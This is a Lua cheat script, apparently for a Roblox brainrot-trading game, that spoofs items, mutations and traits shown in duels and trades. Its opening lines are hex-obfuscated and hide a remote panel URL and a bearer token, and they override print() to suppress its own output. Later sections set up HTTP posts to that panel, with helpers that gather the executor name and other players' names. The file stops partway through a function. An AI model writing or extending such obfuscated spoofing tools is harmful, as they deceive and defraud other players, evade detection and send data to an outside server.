pcall(function() local p=print if type(p)=="function" then print=function(...) local n=select("#",...) local t={} for i=1,n do t[#t+1]=tostring((select(i,...))) end local s=table.concat(t," ") if s:find("Duel Remote",1,true) or s:find("Jugador:",1,true) or s:find("Broadcast",1,true) or not s:find("[%w]") then return end return p(...) end end end)
local function _0x1(s)return(s:gsub("..",function(h)return string.char(tonumber(h,16))end))end
local _0x2={_0x1("68747470733a2f2f63686f636f6c612d6475656c2d73706f6f6665722d76697375616c2e63686f636f6c61736372697074657a2e776f726b6572732e646576"),_0x1("383930313362393333636635663966623363633061303632313032323362626462333131623232373437343332633234"),_0x1("7363725f656563623466646334313837"),_0x1("7363726970742e6c756174657374")}
local _0x3={[_0x1("4150495f55524c")]=_0x2[1],[_0x1("544f4b454e")]=_0x2[2],[_0x1("434c49454e545f4944")]=_0x2[3],[_0x1("5343524950545f4e414d45")]=_0x2[4],[_0x1("504f4c4c5f494e54455256414c")]=1.5,[_0x1("52455452595f494e54455256414c")]=4}
local _0x4=(getfenv and getfenv())or _G
_0x4[_0x1("43484f434f4c415f4455454c5f434f4e464947")]=_0x3
-- Duel Remote — core para ofuscar.
-- El panel antepone por cliente: CHOCOLA_DUEL_CONFIG = { API_URL, TOKEN, CLIENT_ID, POLL_INTERVAL, RETRY_INTERVAL }.
-- Lógica de swap/broadcast adaptada del Duel Swapper del taller.

local INJECTED = CHOCOLA_DUEL_CONFIG
if type(INJECTED) ~= "table" or type(INJECTED.API_URL) ~= "string" or type(INJECTED.TOKEN) ~= "string" or INJECTED.TOKEN == "" then
    warn("Chocola Duel: configuración ausente; descarga el script desde el panel")
    return
end

local CONFIG = {
    API_URL = (tostring(INJECTED.API_URL):gsub("/+$", "")),
    TOKEN = tostring(INJECTED.TOKEN),
    CLIENT_ID = tostring(INJECTED.CLIENT_ID or ""),
    POLL_INTERVAL = tonumber(INJECTED.POLL_INTERVAL) or 1.5,
    RETRY_INTERVAL = tonumber(INJECTED.RETRY_INTERVAL) or 4,
}

local Players = game:GetService("Players")
local UserInputService = game:GetService("UserInputService")
local RunService = game:GetService("RunService")
local RS = game:GetService("ReplicatedStorage")
local Workspace = game:GetService("Workspace")
local HttpService = game:GetService("HttpService")
local MarketplaceService = game:GetService("MarketplaceService")
local LocalPlayer = Players.LocalPlayer

-- ── MÓDULOS NATIVOS ───────────────────────────────────────
-- Se resuelven por nombre cuando el juego ya replicó ReplicatedStorage,
-- no una sola vez al cargar el script (queue_on_teleport puede correr antes).
local BrainrotAssets = nil
local NativeTraits = nil
local nativeResolveAt = -1

local function RequireRSChild(path, timeout)
    local node = RS
    for part in string.gmatch(path, "[^%.]+") do
        local ok, child = pcall(function()
            return node:FindFirstChild(part) or node:WaitForChild(part, timeout or 0.2)
        end)
        if not ok or not child then return nil end
        node = child
    end
    local ok, mod = pcall(require, node)
    if ok then return mod end
    return nil
end

local function ResolveNativeModules()
    if BrainrotAssets and NativeTraits then return end
    local now = tick()
    if now - nativeResolveAt < 0.2 then return end
    nativeResolveAt = now
    if not BrainrotAssets then BrainrotAssets = RequireRSChild("Shared.BrainrotAssets", 0.2) end
    if not NativeTraits then NativeTraits = RequireRSChild("Datas.Traits", 0.2) end
end

-- ── TEMA (panel de oferta) ───────────────────────────────
local BTNGRN = Color3.fromRGB(70, 170, 100)
local BTNRED = Color3.fromRGB(205, 55, 55)
local TEXT = Color3.fromRGB(248, 244, 246)
local SUBTEXT = Color3.fromRGB(170, 176, 190)
local GREEN = Color3.fromRGB(110, 235, 130)
local CARD_BG = Color3.fromRGB(38, 43, 52)
local CARD_STROKE = Color3.fromRGB(76, 200, 84)
local PANEL_BG = Color3.fromRGB(28, 32, 40)

-- ── TODOS LOS BRAINROTS ──────────────────────────────────
local ALL_BRAINROTS = {
    "1x1x1x1",
    "25",
    "4th Bros",
    "67",
    "Abyssaloco",
    "Agarrini la Coalini",
    "Agarrini la Palini",
    "Antonio",
    "Aquarino",
    "Arcadopus",
    "Arcadragon",
    "Bacuru and Egguru",
    "Ball Bros",
    "Balloon Baboon",
    "Bananito",
    "Bananito Skelito",
    "Baskito",
    "Bat-in-the-Box",
    "Bearito Cabinito",
    "Berryno",
    "Bird Bros",
    "Bisonte Giuppitere",
    "Blackhole Goat",
    "Bling Luming",
    "Boatito Auratito",
    "Bombardiro Vaccariro",
    "Boo Boo Rocket",
    "Boppin Bunny",
    "Brunito Marsito",
    "Bufalino Boomberino",
    "Buho de Volto",
    "Bumbatron",
    "Bunito Bunito Spinito",
    "Bunny and Eggy",
    "Bunny Bunny Bunny Sahur",
    "Bunnyman",
    "Buntteo",
    "Burguro And Fryuro",
    "Burrito Bandito",
    "Burrito Bat",
    "Cabin Bros",
    "Camera Ramena",
    "Candini Fluffini",
    "Cangurato Gelato",
    "Capibaro Celestino",
    "Capitano Americano",
    "Capitano Gullini",
    "Capitano Moby",
    "Cash or Card",
    "Caylusaurus",
    "Celestial Pegasus",
    "Celularcini Viciosini",
    "Cerberus",
    "Chachechi",
    "Chicken Zombie",
    "Chicleteira Bicicleteira",
    "Chicleteira Champeona",
    "Chicleteira Cupideira",
    "Chicleteira Noelteira",
    "Chicleteira Surfeiteira",
    "Chicleteirina Bicicleteirina",
    "Chicli Chicla",
    "Chill Puppy",
    "Chillin Chili",
    "Chimnino",
    "Chipso and Queso",
    "Churrito Bunnito",
    "Cigno Fulgoro",
    "Cloverat Clapat",
    "Co Co Co Sahur",
    "Cobra Gelato",
    "Coco and Mango",
    "Cola Cat",
    "Conetto Morsetto",
    "Cooki and Milki",
    "Craburger",
    "Cuadramat and Pakrahmatmamat",
    "Cupid Cupid Sahur",
    "Cupid Hotspot",
    "Deputy Leopard",
    "Digi Narwhal",
    "Dino Gingerino",
    "DJ Panda",
    "Donkeyturbo Express",
    "Draculino",
    "Dragon Aquanini",
    "Dragon Cannelloni",
    "Dragon Frostini",
    "Dragon Gingerini",
    "Dragon Skeletonini",
    "Dug dug dug",
    "Duggy Bros",
    "Dul Dul Dul",
    "Easter Easter Easter Sahur",
    "Eid Eid Eid Sahur",
    "Elefanto Frigo",
    "Elf-in-the-Box",
    "Esok Goala",
    "Esok Sekolah",
    "Eviledon",
    "Examen Bros",
    "Extinct Matteo",
    "Extinct Tralalero",
    "Fang Fang Draculang",
    "Fangaro Lupino",
    "Festive 67",
    "Fishboard",
    "Fishino Clownino",
    "Flancito",
    "Flipa Sandala",
    "Flying Dutchman",
    "Fortunu and Cashuru",
    "Foxini Lanternini",
    "Fragola La La La",
    "Fragrama and Chocrama",
    "Frankentteo",
    "Frullato Framingo",
    "Futbolini Skatini",
    "Garama and Madundung",
    "Gattino Hydrantino",
    "Gelatina Volatina",
    "Gelato Lumacho",
    "Giftini Spyderini",
    "Gingee and Tree",
    "Ginger Gerat",
    "Girafini Raftini",
    "Glaciator",
    "Globa Steppa",
    "Globatron",
    "GOAT",
    "Gobblino Uniciclino",
    "Gold and Diamond",
    "Gold Gold Gold",
    "Gorillo Subwoofero",
    "Grabatron",
    "Graipuss Medussi",
    "Granny",
    "Griffin",
    "Grim Cheese",
    "Gub",
    "Guerriro Digitale",
    "Guest 666",
    "Gym Bros",
    "Hippo Golazo",
    "Ho Ho Ho Sahur",
    "Honey Honey Bear",
    "Honey Honey Narwhal",
    "Hopilikalika Hopilikalako",
    "Horegini Boom",
    "Hydra Bunny",
    "Hydra Dragon Cannelloni",
    "Hydra Serpent",
    "Jacko Jakat",
    "Jackorilla",
    "Jelly Moby",
    "Job Job Job Sahur",
    "John Doe",
    "Jolly Jolly Sahur",
    "Jolly Moby",
    "Kalika Bros",
    "Karker Sahur",
    "Karkerkar Kurkur",
    "Ketchuru and Musturu",
    "Ketupat Bros",
    "Ketupat Kepat",
    "Keyman",
    "Kitsune",
    "Kraken",
    "Krampus",
    "La Anniversary Grande",
    "La Breakfast Combinasion",
    "La Casa Boo",
    "La Craft Machine",
    "La Cucaracha",
    "La Easter Grande",
    "La Extinct Grande",
    "La Food Combinasion",
    "La Fuse Machine",
    "La Ginger Sekolah",
    "La Grande Combinasion",
    "La Jolly Grande",
    "La Karkerkar Combinasion",
    "La Lucky Grande",
    "La Romantic Grande",
    "La Sahur Combinasion",
    "La Secret Combinasion",
    "La Spooky Grande",
    "La Supreme Combinasion",
    "La Taco Combinasion",
    "La Vacca Jacko Linterino",
    "La Vacca Lepre Lepreino",
    "La Vacca Prese Presente",
    "La Vacca Saturno Saturnita",
    "Las Sis",
    "Las Tralaleritas",
    "Las Vaquitas Saturnitas",
    "Lavadorito Spinito",
    "Lavamanta",
    "Lionello Casarello",
    "List List List Sahur",
    "Los 25",
    "Los 67",
    "Los Admins",
    "Los Amigos",
    "Los Bros",
    "Los Bunitos",
    "Los Burritos",
    "Los Candies",
    "Los Chicleteiras",
    "Los Chillis",
    "Los Combinasionas",
    "Los Cornis",
    "Los Cucarachas",
    "Los Cupids",
    "Los Dragons",
    "Los Fruits",
    "Los Hackers",
    "Los Hotspotsitos",
    "Los Jobcitos",
    "Los Jolly Combinasionas",
    "Los Karkeritos",
    "Los Keymen",
    "Los Mariachis",
    "Los Matteos",
    "Los Mi Gatitos",
    "Los Mobilis",
    "Los Nooo My Hotspotsitos",
    "Los Planitos",
    "Los Primos",
    "Los Puggies",
    "Los Quesadillas",
    "Los Secret Combinasionas",
    "Los Sekolahs",
    "Los Sigmas",
    "Los Spaghettis",
    "Los Spooky Combinasionas",
    "Los Spyderinis",
    "Los Sweethearts",
    "Los Tacoritas",
    "Los Tangcitos",
    "Los Tictacs",
    "Los Tortus",
    "Los Tralaleritos",
    "Los Treaters",
    "Los Trios",
    "Love Love Bear",
    "Love Love Love Sahur",
    "Lovin Rose",
    "Luck Luck Luck Sahur",
    "Machine Bros",
    "Mariachi Corazoni",
    "Marino Submarino",
    "Medusini and Demonini",
    "Mi Gatito",
    "Mieteteira Bicicleteira",
    "Moby Bros",
    "Money Money Bros",
    "Money Money Cat",
    "Money Money Puggy",
    "Money Money Reindeer",
    "Motorino Bumbino",
    "Nacho Bros",
    "Nacho Spyder",
    "Nachorilla",
    "Naughty Naughty",
    "Noo my Candy",
    "Noo my Eggs",
    "Noo my Examen",
    "Noo my Gold",
    "Noo my Heart",
    "Noo my Present",
    "Noo my Resume",
    "Noobini Bros",
    "Noodle Noodle Poodle",
    "Nooo My Hotspot",
    "Nuclearo Dinossauro",
    "Octoball",
    "Ombrello Topolino",
    "Oni Oni Panda",
    "Orbi Mochi",
    "Orcaledon",
    "Orchidox",
    "Pancake and Syrup",
    "Panda Popanda",
    "Papafrito",
    "Paradiso Axolottino",
    "Pelican Pachetto",
    "Perrito Burrito",
    "Peschito Machito",
    "Phoenix",
    "Pin Pin Pengu",
    "Pirulitoita Bicicleteira",
    "Pizza and Ranch",
    "Plant Bros",
    "Please my Present",
    "Pogo Pogo Penguin",
    "Polaroidini",
    "Pop Pop Petalini",
    "Popcuru and Fizzuru",
    "Pot Hotspot",
    "Pot Pumpkin",
    "Pretzo Robo",
    "Puffino Builderino",
    "Pum Pum Pum",
    "Pumpkini Spyderini",
    "Puppetmaster",
    "Qamar Camelamp",
    "Quackini Snackini",
    "Queen Bee",
    "Quesadilla Crocodila",
    "Quesadillo Vampiro",
    "Rang Ring Bus",
    "Ranito Pepito",
    "Ref Ref Ref Sahur",
    "Reindeer Tralala",
    "Reinito Sleighito",
    "Rexino Ramino",
    "Rico Dinero",
    "Rocco Disco",
    "Rockarino Rockara",
    "Rocketini Frostini",
    "Rosatops Triceratino",
    "Rosetti Tualetti",
    "Rosey and Teddy",
    "Rubiko and Kubiko",
    "Rubrikiko",
    "Rudo Frigo",
    "S'more Serat",
    "Sammyni Bros",
    "Sammyni Cakini",
    "Sammyni Fattini",
    "Sammyni Spookyni",
    "Sammyni Spyderini",
    "Sammyni Truckini",
    "Sand Sand Sand",
    "Santa Hotspot",
    "Santteo",
    "Scarino Crowino",
    "Scary Bros",
    "Scorpi Bros",
    "Scorpi Inferni",
    "Scorpino Coasterino",
    "Serafinna Medusella",
    "Signore Carapace",
    "Sir Mangus",
    "Skelly and Coffy",
    "Ski Ski Skunki",
    "Skooter Skelly",
    "Snailo Clovero",
    "Spaghetti Tualetti",
    "Spinny Bros",
    "Spinny Hammy",
    "Spooketti Tualetti",
    "Spooky and Pumpky",
    "Spooky Kart",
    "Spooky Spooky Sahur",
    "Steakini Fattini",
    "Strawberrita",
    "Sushi Inu",
    "Swag Soda",
    "Swaggy Bros",
    "Syrup Samurai",
    "Tacorillo Crocodillo",
    "Tacorita Bicicleta",
    "Tacoturbo Tacorito",
    "Tang Bros",
    "Tang Tang Keletang",
    "Tang Tang Krampulang",
    "Telemorte",
    "Tic Bros",
    "Tictac Sahur",
    "Timmy Bros",
    "Tirilikalika Tirilikalako",
    "To to to Sahur",
    "Toro Españolo",
    "Torrtuginni Dragonfrutini",
    "Torrtuginni Festivini",
    "Tosto Dino",
    "Tralaledon",
    "Trenostruzzo Turbo 4000",
    "Trickolino",
    "Triplito Tralaleritos",
    "Tris di Dolcini",
    "Tuff Toucan",
    "Var Var Var",
    "Ventoliero Pavonero",
    "Venuspino",
    "Vulturino Skeletono",
    "W or L",
    "X-Mas Spirit",
    "Yess my Examen",
    "Yess my Resume",
    "Yetimatic",
    "Zebrino Pianino",
    "Zombie Bowl",
    "Zombie Tralala",
    "Headless Horseman",
    "John Pork",
    "Meowl",
    "Skibidi Toilet",
    "Spyder Elephant",
    "Strawberry Elephant",
}

local function IsKnownBrainrot(name)
    for _, n in ipairs(ALL_BRAINROTS) do
        if n == name then return true end
    end
    return false
end

local IS_BRAINROT = {}
for _, n in ipairs(ALL_BRAINROTS) do IS_BRAINROT[n] = true end

-- Ajuste del modelo en ViewportFrame de respaldo (el script tuner imprime estos valores)
local VIEW_TUNE = {
    offsetX = 0,
    offsetY = 0,
    offsetZ = 0,
    zoom = 1.0,
    yaw = 0,
    fov = 50,
}

local VALID_MUTATIONS = {
    None = true, Gold = true, Diamond = true, Bloodrot = true, Rainbow = true,
    Candy = true, Lava = true, Galaxy = true, YinYang = true, Radioactive = true,
    Cursed = true, Divine = true, Cyber = true, Phantom = true, Crystal = true,
    Eclipse = true, Hacker = true,
}

local MUTATION_RGB = {
    Gold        = {{237,178,0},{237,194,86},{215,111,1},{139,74,0},{255,164,164},{255,244,190}},
    Diamond     = {{37,196,254},{116,212,254},{28,137,254},{21,64,254},{160,162,254},{176,255,252}},
    Bloodrot    = {{145,0,27},{154,94,100},{75,0,7},{72,0,2},{121,112,112},{255,152,154}},
    Candy       = {{255,105,180},{255,182,193},{200,50,150},{255,20,147},{255,200,220},{255,240,245}},
    Lava        = {{200,50,0},{255,100,0},{150,20,0},{100,10,0},{255,160,0},{255,220,100}},
    Galaxy      = {{60,0,120},{100,0,180},{30,0,80},{180,0,255},{80,0,160},{200,150,255}},
    YinYang     = {{7,7,9},{20,20,28},{230,230,240},{230,230,240},{128,128,128},{14,12,15}},
    Radioactive = {{100,255,0},{150,255,50},{50,200,0},{0,150,0},{200,255,100},{230,255,180}},
    Cursed      = {{255,23,23},{180,0,0},{120,0,0},{80,0,0},{255,100,100},{255,180,180}},
    Divine      = {{255,215,0},{255,255,200},{200,160,0},{255,240,150},{7,7,9},{255,250,220}},
    Cyber       = {{0,255,255},{0,120,255},{30,30,80},{255,0,255},{80,80,160},{200,255,255}},
    Phantom     = {{140,120,255},{90,70,200},{60,40,120},{20,20,50},{200,190,255},{240,240,255}},
    Crystal     = {{180,240,255},{120,200,255},{220,180,255},{255,255,255},{100,150,255},{230,250,255}},
    Eclipse     = {{30,30,40},{255,140,0},{180,80,0},{10,10,15},{255,200,100},{80,80,90}},
    Hacker      = {{0,255,120},{0,180,80},{10,50,20},{0,90,40},{150,255,180},{20,20,25}},
}

local MUTATION_PALETTES = {}
for name, rows in pairs(MUTATION_RGB) do
    local palette = {}
    for i, rgb in ipairs(rows) do
        palette[i] = Color3.fromRGB(rgb[1], rgb[2], rgb[3])
    end
    MUTATION_PALETTES[name] = palette
end

local MUTATION_CHIP_COLORS = {
    Gold = Color3.fromRGB(170, 125, 20), Diamond = Color3.fromRGB(35, 140, 210),
    Bloodrot = Color3.fromRGB(140, 25, 35), Rainbow = Color3.fromRGB(180, 60, 200),
    Candy = Color3.fromRGB(210, 80, 150), Lava = Color3.fromRGB(190, 70, 20),
    Galaxy = Color3.fromRGB(90, 40, 170), YinYang = Color3.fromRGB(55, 55, 65),
    Radioactive = Color3.fromRGB(70, 160, 30), Cursed = Color3.fromRGB(170, 25, 25),
    Divine = Color3.fromRGB(190, 150, 25), Cyber = Color3.fromRGB(20, 120, 150),
    Phantom = Color3.fromRGB(95, 75, 190), Crystal = Color3.fromRGB(70, 130, 170),
    Eclipse = Color3.fromRGB(80, 50, 25), Hacker = Color3.fromRGB(20, 110, 55),
}

local TRAIT_ICONS = {
    ["Taco"]="rbxassetid://89041930759464",["Nyan"]="rbxassetid://104229924295526",
    ["Galactic"]="rbxassetid://99181785766598",["Fireworks"]="rbxassetid://121100427764858",
    ["Zombie"]="rbxassetid://110723387483939",["Claws"]="rbxassetid://104964195846833",
    ["Glitched"]="rbxassetid://121332433272976",["Bubblegum"]="rbxassetid://100601425541874",
    ["Fire"]="rbxassetid://118283346037788",["Wet"]="rbxassetid://78474194088770",
    ["Snowy"]="rbxassetid://83627475909869",["Cometstruck"]="rbxassetid://127455440418221",
    ["Explosive"]="rbxassetid://97725744252608",["Disco"]="rbxassetid://82620342632406",
    ["10B"]="rbxassetid://134655415681926",["Shark Fin"]="rbxassetid://104985313532149",
    ["Matteo Hat"]="rbxassetid://115664804212096",["Brazil"]="rbxassetid://75650816341229",
    ["Sleepy"]="rbxassetid://115001117876534",["Lightning"]="rbxassetid://139729696247144",
    ["UFO"]="rbxassetid://110910518481052",["Spider"]="rbxassetid://117478971325696",
    ["Strawberry"]="rbxassetid://84731118566493",["Paint"]="rbxassetid://119591742504251",
    ["Skeleton"]="rbxassetid://89591838221335",["Sombrero"]="rbxassetid://95128039793845",
    ["Tie"]="rbxassetid://103610037004911",["Witch Hat"]="rbxassetid://123964048606874",
    ["Indonesia"]="rbxassetid://93350414974589",["Meowl"]="rbxassetid://114748221761549",
    ["John Pork"]="rbxassetid://117176397136731",["RIP Gravestone"]="rbxassetid://123115843719383",
    ["Jackolantern Pet"]="rbxassetid://97054765273857",["Santa Hat"]="rbxassetid://88375043733582",
    ["Reindeer Pet"]="rbxassetid://70894779883038",["Skibidi"]="rbxassetid://83384385019272",
    ["26"]="rbxassetid://80468035315420",["Rose"]="rbxassetid://135489065859287",
    [":3"]="rbxassetid://108293878529172",["Chocolate"]="rbxassetid://81641382604997",
    ["Halo"]="rbxassetid://98316436141359",["Lucky"]="rbxassetid://124098467754457",
    ["Orange Balloon"]="rbxassetid://83111173051279",["Green Balloon"]="rbxassetid://75222826429094",
    ["Blue Balloon"]="rbxassetid://128841931686463",["Red Balloon"]="rbxassetid://119661964026012",
    ["Pink Balloon"]="rbxassetid://114128099162490",["Rainbow Balloon"]="rbxassetid://112821854659961",
    ["Granny"]="rbxassetid://73467619616299",["Bunny Ears"]="rbxassetid://118516289496954",
    ["Orange Egg"]="rbxassetid://76307362192037",["Green Egg"]="rbxassetid://94602857440295",
    ["Blue Egg"]="rbxassetid://109212886335786",["Pink Egg"]="rbxassetid://133939661230277",
}

local IS_TRAIT = {}
for name in pairs(TRAIT_ICONS) do IS_TRAIT[name] = true end

local DUEL_PLACE_ID = 99606176102979
local function IsInDuel()
    return game.PlaceId == DUEL_PLACE_ID
end

-- Colores de mutación de Chocola Finder (respaldo cuando ApplyMutation no cambia el modelo)
local MUTATION_COLORS = {
    Bloodrot = Color3.fromRGB(150, 30, 45),
    Candy = Color3.fromRGB(240, 130, 190),
    Crystal = Color3.fromRGB(150, 220, 255),
    Cursed = Color3.fromRGB(120, 40, 170),
    Cyber = Color3.fromRGB(45, 200, 230),
    Diamond = Color3.fromRGB(170, 240, 255),
    Divine = Color3.fromRGB(255, 230, 150),
    Eclipse = Color3.fromRGB(90, 70, 140),
    Galaxy = Color3.fromRGB(90, 60, 200),
    Gold = Color3.fromRGB(230, 190, 70),
    Hacker = Color3.fromRGB(60, 220, 120),
    Lava = Color3.fromRGB(230, 100, 40),
    Phantom = Color3.fromRGB(110, 120, 150),
    Radioactive = Color3.fromRGB(150, 230, 50),
    Rainbow = Color3.fromRGB(255, 120, 120),
    YinYang = Color3.fromRGB(200, 200, 210),
}

local function MutationKeyOf(text)
    return (string.lower(tostring(text or "")):gsub("[%s%p]", ""))
end

local function MutationColorFor(mutation)
    if type(mutation) == "string" then
        local direct = MUTATION_COLORS[mutation]
        if direct then return direct end
        local want = MutationKeyOf(mutation)
        for key, color in pairs(MUTATION_COLORS) do
            if MutationKeyOf(key) == want then return color end
        end
    end
    return Color3.fromRGB(70, 120, 175)
end

local animalsMutationModule = nil
local function GetAnimalsMutationModule()
    if animalsMutationModule then return animalsMutationModule end
    local module = RequireRSChild("Shared.Animals", 0.2)
    if type(module) == "table" and type(module.ApplyMutation) == "function" then
        animalsMutationModule = module
        return module
    end
    return nil
end

local function ColorStateOf(target)
    local r, g, b, count = 0, 0, 0, 0
    for _, part in ipairs(target:GetDescendants()) do
        if part:IsA("BasePart") then
            local c = part.Color
            r, g, b, count = r + c.R, g + c.G, b + c.B, count + 1
        end
    end
    return r, g, b, count, #target:GetDescendants()
end

-- Igual que tintWithMutation de Chocola Finder: tinte uniforme sin destruir SurfaceAppearance.
local function TintWithMutation(model, mutation)
    if type(mutation) ~= "string" or mutation == "" or mutation == "None" then return end
    local color = MutationColorFor(mutation)
    if not color then return end
    for _, part in ipairs(model:GetDescendants()) do
        if part:IsA("BasePart") then
            pcall(function()
                part.Color = part.Color:Lerp(color, 0.65)
            end)
        end
    end
end

local function ApplyMutationVisual(model, animalName, mutation, allowGameApi)
    if not model or not mutation or mutation == "" or mutation == "None" then return false end

    -- Primero la API real del juego con la firma de viewport:
    --   Animals:ApplyMutation(modelo, animal, mutación, isViewport)
    -- (lógica de applyMutationSafe de Chocola Finder). Si falla o no cambia
    -- el modelo, se aplica el tinte de respaldo.
    local applied = false
    local animals = GetAnimalsMutationModule()
    if animals and type(animals.ApplyMutation) == "function" then
        local r0, g0, b0, _, parts0 = ColorStateOf(model)
        local ok = pcall(function()
            animals:ApplyMutation(model, animalName, mutation, true)
        end)
        local r1, g1, b1, _, parts1 = ColorStateOf(model)
        if ok and (math.abs(r1 - r0) + math.abs(g1 - g0) + math.abs(b1 - b0) > 0.005 or parts1 ~= parts0) then
            applied = true
        end
    end
    if not applied then
        TintWithMutation(model, mutation)
    end
    return applied
end

local function NormalizeMutation(value)
    local m = tostring(value or "")
    if m == "" or m == "None" or not VALID_MUTATIONS[m] then return "" end
    return m
end

local function NormalizeTraits(value)
    local out = {}
    local seen = {}
    if type(value) == "table" then
        for _, item in ipairs(value) do
            local name = tostring(item)
            if IS_TRAIT[name] and not seen[name] and #out < 8 then
                seen[name] = true
                out[#out + 1] = name
            end
        end
    end
    return out
end

local function NormalizeMode(value)
    local m = string.lower(tostring(value or "duel"))
    if m == "trade" or m == "tradespoofer" or m == "trade_spoofer" then return "trade" end
    return "duel"
end

local function GetTradeExtension()
    local ext = rawget(_G, "__CHOCOLA_TRADE_EXT")
    if type(ext) == "table" then return ext end
    if type(getgenv) == "function" then
        local ok, env = pcall(getgenv)
        if ok and type(env) == "table" then
            ext = rawget(env, "__CHOCOLA_TRADE_EXT")
            if type(ext) == "table" then return ext end
        end
    end
    return nil
end

-- ── HELPERS ──────────────────────────────────────────────
local function GetSafeParent()
    if typeof(gethui) == "function" then
        local ok, h = pcall(gethui)
        if ok and h then return h end
    end
    local ok2, pg = pcall(function() return LocalPlayer.PlayerGui end)
    if ok2 and pg then return pg end
    return game:GetService("CoreGui")
end

local function New(cls, props)
    local ok, obj = pcall(Instance.new, cls)
    if not ok or not obj then return nil end
    if props then
        for k, v in pairs(props) do
            pcall(function() obj[k] = v end)
        end
    end
    return obj
end

local function Corner(p, r)
    local c = Instance.new("UICorner")
    c.CornerRadius = UDim.new(0, r or 6)
    c.Parent = p
    return c
end

local function MakeDraggable(frame, handle)
    handle = handle or frame
    local dragging = false
    local dragStart = nil
    local startPos = nil

    local function update(input)
        local delta = input.Position - dragStart
        frame.Position = UDim2.new(
            startPos.X.Scale,
            startPos.X.Offset + delta.X,
            startPos.Y.Scale,
            startPos.Y.Offset + delta.Y
        )
    end

    handle.InputBegan:Connect(function(input)
        if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
            dragging = true
            dragStart = input.Position
            startPos = frame.Position
            input.Changed:Connect(function()
                if input.UserInputState == Enum.UserInputState.End then
                    dragging = false
                end
            end)
        end
    end)

    handle.InputChanged:Connect(function(input)
        if input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch then
            if dragging then update(input) end
        end
    end)

    UserInputService.InputChanged:Connect(function(input)
        if dragging and (input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch) then
            update(input)
        end
    end)
end

-- ── HTTP HACIA EL PANEL ──────────────────────────────────
local requestFn = nil
do
    if syn and syn.request then
        requestFn = syn.request
    elseif http_request then
        requestFn = http_request
    elseif request then
        requestFn = request
    elseif fluxus and fluxus.request then
        requestFn = fluxus.request
    end
end

local function HttpPost(path, payload)
    local okEnc, body = pcall(function() return HttpService:JSONEncode(payload) end)
    if not okEnc or not body then return nil, 0 end

    local url = CONFIG.API_URL .. path
    local headers = {
        ["Content-Type"] = "application/json",
        ["Authorization"] = "Bearer " .. CONFIG.TOKEN,
    }
    local raw, status = nil, 0

    if requestFn then
        local ok, res = pcall(requestFn, { Url = url, Method = "POST", Headers = headers, Body = body })
        if ok and type(res) == "table" then
            raw = res.Body or res.body
            status = tonumber(res.StatusCode or res.status_code or 0) or 0
        end
    end

    if raw == nil then
        local ok, res = pcall(function()
            return HttpService:RequestAsync({ Url = url, Method = "POST", Headers = headers, Body = body })
        end)
        if ok and type(res) == "table" then
            raw = res.Body
            status = tonumber(res.StatusCode or 0) or 0
        end
    end

    if type(raw) ~= "string" then return nil, status end
    if status == 0 then status = 200 end
    local okDec, data = pcall(function() return HttpService:JSONDecode(raw) end)
    if okDec and type(data) == "table" then return data, status end
    return nil, status
end

-- ── EVENTOS PARA EL REGISTRO DEL PANEL ───────────────────
local outgoingEvents = {}

local function PushEvent(kind, text)
    if #outgoingEvents >= 30 then table.remove(outgoingEvents, 1) end
    outgoingEvents[#outgoingEvents + 1] = {
        type = tostring(kind or "event"):sub(1, 24),
        text = tostring(text or kind or "event"):sub(1, 200),
    }
end

-- ── INFORMACIÓN DEL JUGADOR ──────────────────────────────
local cachedGameName = nil
local function GetGameName()
    if cachedGameName ~= nil then return cachedGameName end
    local ok, info = pcall(function() return MarketplaceService:GetProductInfo(game.PlaceId) end)
    cachedGameName = (ok and info and info.Name) or ""
    return cachedGameName
end

local function GetExecutorName()
    local ok, name = pcall(function()
        if identifyexecutor then return identifyexecutor() end
    end)
    if ok and type(name) == "string" and name ~= "" then return name end
    if syn then return "Synapse" end
    if fluxus then return "Fluxus" end
    if request or http_request then return "Executor HTTP" end
    return "Unknown"
end

local function GetServerPlayers()
    local out = {}
    for _, p in ipairs(Players:GetPlayers()) do
        if #out >= 100 then break end
        out[#out + 1] = p.DisplayName .. " (@" .. p.Name .. ")"
    end
    return out
end

-- ── BROADCAST AL RECEPTOR (mismo contrato del swapper) ───
local currentSlot = "Main"
local currentBrainrot = ""
local currentMutation = ""
local currentTraits = ""

local function BroadcastChoice(slot, name, mutation, traits)
    currentSlot = slot
    currentBrainrot = name
    currentMutation = tostring(mutation or "")
    currentTraits = type(traits) == "table" and table.concat(traits, ", ") or ""

    local rsFolder = RS:FindFirstChild("DuelSpoofSync")
    if not rsFolder then
        rsFolder = Instance.new("Folder")
        rsFolder.Name = "DuelSpoofSync"
        rsFolder.Parent = RS
    end
    rsFolder:SetAttribute("Slot", currentSlot)
    rsFolder:SetAttribute("Brainrot", currentBrainrot)
    rsFolder:SetAttribute("Mutation", currentMutation)
    rsFolder:SetAttribute("Traits", currentTraits)
    rsFolder:SetAttribute("Time", tick())

    local wsFolder = Workspace:FindFirstChild("DuelSpoofSync")
    if not wsFolder then
        wsFolder = Instance.new("Folder")
        wsFolder.Name = "DuelSpoofSync"
        wsFolder.Parent = Workspace
    end
    wsFolder:SetAttribute("Slot", currentSlot)
    wsFolder:SetAttribute("Brainrot", currentBrainrot)
    wsFolder:SetAttribute("Mutation", currentMutation)
    wsFolder:SetAttribute("Traits", currentTraits)
    wsFolder:SetAttribute("Time", tick())
end

task.spawn(function()
    while true do
        task.wait(1)
        if currentBrainrot ~= "" then
            pcall(function()
                local rsFolder = RS:FindFirstChild("DuelSpoofSync")
                if rsFolder then
                    rsFolder:SetAttribute("Slot", currentSlot)
                    rsFolder:SetAttribute("Brainrot", currentBrainrot)
                    rsFolder:SetAttribute("Mutation", currentMutation)
                    rsFolder:SetAttribute("Traits", currentTraits)
                    rsFolder:SetAttribute("Time", tick())
                end
                local wsFolder = Workspace:FindFirstChild("DuelSpoofSync")
                if wsFolder then
                    wsFolder:SetAttribute("Slot", currentSlot)
                    wsFolder:SetAttribute("Brainrot", currentBrainrot)
                    wsFolder:SetAttribute("Mutation", currentMutation)
                    wsFolder:SetAttribute("Traits", currentTraits)
                    wsFolder:SetAttribute("Time", tick())
                end
            end)
        end
    end
end)

-- ── PLOT Y LIMPIEZA ──────────────────────────────────────
local function GetPlayerPlot()
    local plots = Workspace:FindFirstChild("Plots")
    if not plots then return nil end
    local char = LocalPlayer.Character
    if not char then return nil end
